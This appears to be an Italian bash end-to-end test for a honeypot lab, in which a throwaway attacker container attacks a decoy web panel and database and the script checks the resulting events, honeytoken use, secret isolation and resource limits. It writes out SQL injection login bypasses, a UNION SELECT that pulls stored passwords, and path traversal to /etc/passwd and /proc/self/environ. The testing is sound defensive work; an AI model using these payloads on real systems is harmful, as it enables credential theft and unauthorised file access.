#!/usr/bin/env bash
# Prova end-to-end dei passi 4 e 7: il percorso di un attaccante vero contro pannello web e
# database esca, e gli eventi che ne restano.
#   pannello: login fallito -> SQL injection -> login con la password rubata -> path traversal
#             -> documento con l'honeytoken HT-01
#   database: password sbagliata -> accesso con HT-01 -> tentativo di scrittura -> superuser
#             -> limiti di risorse e di connessioni
# Gira in un progetto Compose separato ("decoy-e2e-web"): non tocca il laboratorio.
# Uso:  bash tests/e2e/web-db.sh   (KEEP=1 per lasciarlo acceso, SKIP_BUILD=1 se già costruito)
set -euo pipefail
cd "$(dirname "$0")/../.."

export COMPOSE_PROJECT_NAME=decoy-e2e-web
export SSH_BACKEND_SUBNET=10.89.4.0/29 SSH_TRAP_BACKEND_IP=10.89.4.2
export DECOY_USERS="admin:e2e-web-unused"
export DB_SUPERUSER_PASSWORD="e2e-Super-$RANDOM$RANDOM"
export PANEL_DB_PASSWORD="e2e-Panel-$RANDOM"
export HT01_DB_PASSWORD="HT01-e2e-$RANDOM$RANDOM"
export GIT_DEPLOY_PASSWORD=e2e-git-deploy HT02_CI_DB_PASSWORD=e2e-ht02-ci HT03_SSH_DB_PASSWORD=e2e-ht03-ssh \
       HT04_SSH_PASSWORD=e2e-ht04-svc
DC="docker compose"
WEB=http://intranet.local
ok()   { echo "  [OK]   $*"; }
fail() { echo "  [FAIL] $*"; $DC logs --tail=40 web-panel db-trap; exit 1; }
# l'attaccante: container usa e getta su decoy-net, con curl e psql
attacker() { $DC run --rm -T attacker bash -c "$1"; }
cleanup() { [[ "${KEEP:-0}" == 1 ]] || $DC --profile tools down -v >/dev/null 2>&1; }
trap cleanup EXIT

echo "== Avvio database e pannello (progetto $COMPOSE_PROJECT_NAME)"
[[ "${SKIP_BUILD:-0}" == 1 ]] || $DC --profile tools build -q db-trap web-panel attacker
$DC up -d db-trap web-panel >/dev/null

echo "== Attendo che il pannello risponda"
for i in $(seq 1 60); do
  code=$(attacker "curl -s -o /dev/null -w '%{http_code}' $WEB/login" 2>/dev/null || true)
  [[ "$code" == 200 ]] && break
  sleep 2; [[ $i == 60 ]] && fail "il pannello non risponde"
done
ok "pannello raggiungibile come intranet.local"

echo "== 1. Senza login le pagine interne rimandano al login"
code=$(attacker "curl -s -o /dev/null -w '%{http_code}' $WEB/clienti")
[[ "$code" == 302 ]] || fail "atteso 302, ottenuto $code"
ok "302 verso /login"

echo "== 2. Login con password sbagliata"
attacker "curl -s -d 'username=admin&password=admin123' $WEB/login" | grep -q "Credenziali non valide" \
  || fail "login sbagliato non rifiutato"
ok "rifiutato"

echo "== 2b. SQL injection nel login (RF27): si entra come admin senza password"
OUT=$(attacker "
  curl -s -c /tmp/j --data-urlencode \"username=admin' --\" -d 'password=x' $WEB/login -o /dev/null -w '%{http_code}\n'
  curl -s -b /tmp/j $WEB/clienti -o /dev/null -w '%{http_code}\n'
  curl -s --data-urlencode 'username=admin' --data-urlencode \"password=Segreta-77' OR '1'='1\" $WEB/login -o /dev/null -w '%{http_code}\n'
  curl -s --data-urlencode 'username=admin' --data-urlencode \"password=Segreta-78' sbagliata\" $WEB/login -o /dev/null -w '%{http_code}\n'
")
[[ "$(tr -d '\r' <<<"$OUT" | xargs)" == "302 200 302 200" ]] || fail "SQL injection nel login: attesi 302 200 302 200, ottenuti $(xargs <<<"$OUT")"
ok "nel campo utente e nel campo password; una query sbagliata non mostra errori del database"

echo "== 3. SQL injection: estraggo le password del pannello"
# La ricerca richiede una sessione: l'attaccante entra con un account a bassi privilegi
# (l.caputo, magazzino) e con la UNION legge la tabella utenti_pannello, admin compreso.
# Nella pagina ogni riga è su due righe HTML:  <td>0</td><td>admin</td>  poi  <td>PASSWORD</td>...
STOLEN=$(attacker "
  curl -s -c /tmp/j -d 'username=l.caputo&password=Primavera26' $WEB/login -o /dev/null
  curl -s -b /tmp/j --get --data-urlencode \"q=zzz' UNION SELECT 0, username, password, ruolo FROM utenti_pannello --\" $WEB/clienti
" | tr -d '\r' | grep -A1 '<td>admin</td>' | tail -n1 | sed -n 's:^ *<td>\([^<]*\)</td>.*:\1:p')
[[ "$STOLEN" == "Gestionale!2024" ]] || fail "password di admin non estratta (ottenuto: '$STOLEN')"
ok "estratta la password di admin dalla tabella utenti_pannello"

echo "== 4. Login come admin con la password rubata, poi path traversal"
OUT=$(attacker "
  curl -s -c /tmp/j -d 'username=admin&password=$STOLEN' $WEB/login -o /dev/null -w '%{http_code}\n'
  curl -s -b /tmp/j --get --data-urlencode 'nome=../../../etc/passwd' $WEB/documenti/scarica | head -n1
")
echo "$OUT" | grep -q '^302$' || fail "login come admin non riuscito"
echo "$OUT" | grep -q '^root:x:0:0' || fail "path traversal non riuscito"
ok "letto /etc/passwd del container esca uscendo dalla cartella documenti"

echo "== 5. Il path traversal non brucia l'esca e non espone segreti reali"
# /proc/self/environ e il file degli eventi rivelerebbero che è un honeypot: devono dare 404
CODES=$(attacker "
  curl -s -c /tmp/j -d 'username=admin&password=$STOLEN' $WEB/login -o /dev/null
  for n in ../../../proc/self/environ ../../../var/log/decoy/web/events.jsonl ../../../app/web-panel.jar; do
    curl -s -o /dev/null -w '%{http_code}\n' -b /tmp/j --get --data-urlencode \"nome=\$n\" $WEB/documenti/scarica
  done
")
[[ "$(echo "$CODES" | tr -d '\r' | sort -u)" == 404 ]] || fail "letti file che bruciano l'esca (codici: $(echo $CODES))"
# e comunque nel container del pannello non c'è nessun segreto vero: si cerca il VALORE della
# password del superuser, non solo il nome della variabile
ENVP=$($DC exec -T web-panel env)
echo "$ENVP" | grep -q "^PANEL_DB_PASSWORD=" || fail "prova non valida: ambiente del pannello non letto"
echo "$ENVP" | grep -qF "$DB_SUPERUSER_PASSWORD" && fail "la password del superuser è nel container del pannello"
if echo "$ENVP" | grep -qiE "^(POSTGRES_PASSWORD|DB_SUPERUSER|COLLECTOR|FLUENT|INGEST_TOKEN)"; then
  fail "nel container del pannello ci sono segreti che non devono esserci"
fi
# un 404 da solo arriverebbe anche se quei file non esistessero: devono essere 3 blocchi veri
NB=$($DC exec -T web-panel grep -c '"blocked":true' /var/log/decoy/web/events.jsonl || true)
[[ "$NB" == 3 ]] || fail "attesi 3 download bloccati negli eventi, trovati $NB"
ok "/proc, eventi e jar non leggibili (404, 3 eventi blocked); nell'ambiente solo credenziali esca"

echo "== 6. Il documento con l'honeytoken HT-01"
HT=$(attacker "
  curl -s -c /tmp/j -d 'username=admin&password=$STOLEN' $WEB/login -o /dev/null
  curl -s -b /tmp/j --get --data-urlencode 'nome=accesso-db-backup.txt' $WEB/documenti/scarica
" | sed -n 's/^Password: *//p' | tr -d '\r')
[[ "$HT" == "$HT01_DB_PASSWORD" ]] || fail "HT-01 non trovato nel documento"
ok "trovate le credenziali backup@db-prod.internal"

echo "== 7. Database: password sbagliata, poi accesso con HT-01"
if attacker "PGPASSWORD=sbagliata psql -h db-prod.internal -U backup -d gestionale -c 'select 1'" >/dev/null 2>&1; then
  fail "accesso al database con password sbagliata"
fi
N=$(attacker "PGPASSWORD='$HT' psql -h db-prod.internal -U backup -d gestionale -tAc 'select count(*) from clienti'")
[[ "$(echo "$N" | tr -d '\r ')" == 12 ]] || fail "accesso con HT-01 non riuscito ($N)"
ok "rifiutato con password sbagliata; con HT-01 legge 12 clienti"

echo "== 8. Con HT-01 non si scrive, e il superuser non entra dalla rete"
if attacker "PGPASSWORD='$HT' psql -h db-prod.internal -U backup -d gestionale -c 'delete from clienti'" >/dev/null 2>&1; then
  fail "il ruolo backup ha potuto cancellare"
fi
if attacker "PGPASSWORD='$DB_SUPERUSER_PASSWORD' psql -h db-prod.internal -U postgres -d gestionale -c 'select 1'" >/dev/null 2>&1; then
  fail "il superuser postgres entra dalla rete"
fi
ok "DELETE negato al ruolo backup; superuser rifiutato anche con la password giusta"

echo "== 9. Gli eventi del pannello"
EV=$($DC exec -T web-panel cat /var/log/decoy/web/events.jsonl)
for t in web.access.denied web.login.failed web.login.success web.search web.download; do
  echo "$EV" | grep -q "\"type\":\"$t\"" || fail "manca un evento $t"
done
echo "$EV" | grep -q 'UNION SELECT' || fail "il payload della SQL injection non è nell'evento"
echo "$EV" | grep -q '../../../etc/passwd' || fail "il path traversal non è nell'evento"
echo "$EV" | grep -qE 'admin123|Segreta-7' && fail "una password tentata è finita negli eventi"
grep -q "\"username\":\"admin' --\"" <<< "$EV" || fail "la SQL injection nel login non è nell'evento"
grep -q '"password_injection":true' <<< "$EV" || fail "la SQL injection nella password non è segnalata"
ok "accesso negato, login fallito/riuscito, ricerca con UNION, download con ../ (nessuna password)"

echo "== 10. Il log del database"
DBLOG=$($DC exec -T db-trap sh -c 'cat /var/log/decoy/db/*.json 2>/dev/null')
echo "$DBLOG" | grep -q 'password authentication failed for user \\"backup\\"' || fail "manca l'autenticazione fallita"
echo "$DBLOG" | grep -q 'connection authorized: user=backup' || fail "manca l'accesso con HT-01"
echo "$DBLOG" | grep -q 'connection authorized: user=panel_app' || fail "mancano gli accessi del pannello"
echo "$DBLOG" | grep -q 'pg_hba.conf rejects connection' || fail "manca il rifiuto del superuser"
ok "nel log JSON: login fallito, accesso con HT-01, accessi del pannello, superuser rifiutato"

echo "== 10b. Le password provate sul pannello non finiscono nel log del database (RS17)"
# la query di login è concatenata: contiene la password. Per questo le query del pannello, anche quelle
# sbagliate, non vanno nel log del database; la SQL injection è per intero negli eventi del pannello
for pw in admin123 Primavera26 Segreta-77 Segreta-78 "$STOLEN"; do
  if grep -qF -- "$pw" <<< "$DBLOG"; then fail "password del pannello in chiaro nel log del database: $pw"; fi
done
if grep -q 'FROM utenti_pannello WHERE' <<< "$DBLOG"; then fail "la query di login è nel log del database"; fi
ok "nessuna password e nessuna query di login nel log del database, nemmeno dopo un errore di sintassi"

echo "== 11. Limiti di risorse sulle esche (con HT-01 il timeout si può azzerare)"
for s in db-trap web-panel; do
  LIM=$(docker inspect -f '{{.HostConfig.NanoCpus}} {{.HostConfig.Memory}} {{.HostConfig.PidsLimit}}' "$($DC ps -q $s)")
  case $s in
    db-trap)   want="1000000000 536870912 200" ;;
    web-panel) want="1000000000 805306368 300" ;;
  esac
  [[ "$LIM" == "$want" ]] || fail "$s: limiti CPU/RAM/processi '$LIM', attesi '$want'"
done
OUT=$(attacker "
  for i in 1 2 3; do PGPASSWORD='$HT' psql -h db-prod.internal -U backup -d gestionale -tAc 'select pg_sleep(8)' >/dev/null 2>&1 & done
  sleep 3
  PGPASSWORD='$HT' psql -h db-prod.internal -U backup -d gestionale -tAc 'select 1' 2>&1
  wait
")
echo "$OUT" | grep -q 'too many connections for role' || fail "la quarta connessione di backup è stata accettata: $OUT"
# anche senza timeout, un ordinamento enorme non può riempire il disco con file temporanei
OUT=$(attacker "PGPASSWORD='$HT' psql -h db-prod.internal -U backup -d gestionale -tAc 'SET statement_timeout=0; SELECT g FROM generate_series(1,50000000) g ORDER BY g DESC LIMIT 1' 2>&1" || true)
echo "$OUT" | grep -q 'temporary file size exceeds' || fail "nessun limite ai file temporanei: $OUT"
ok "db-trap e web-panel con limiti di CPU, RAM e processi; backup: 3 connessioni, 100 MB di file temporanei"

echo "PASS"
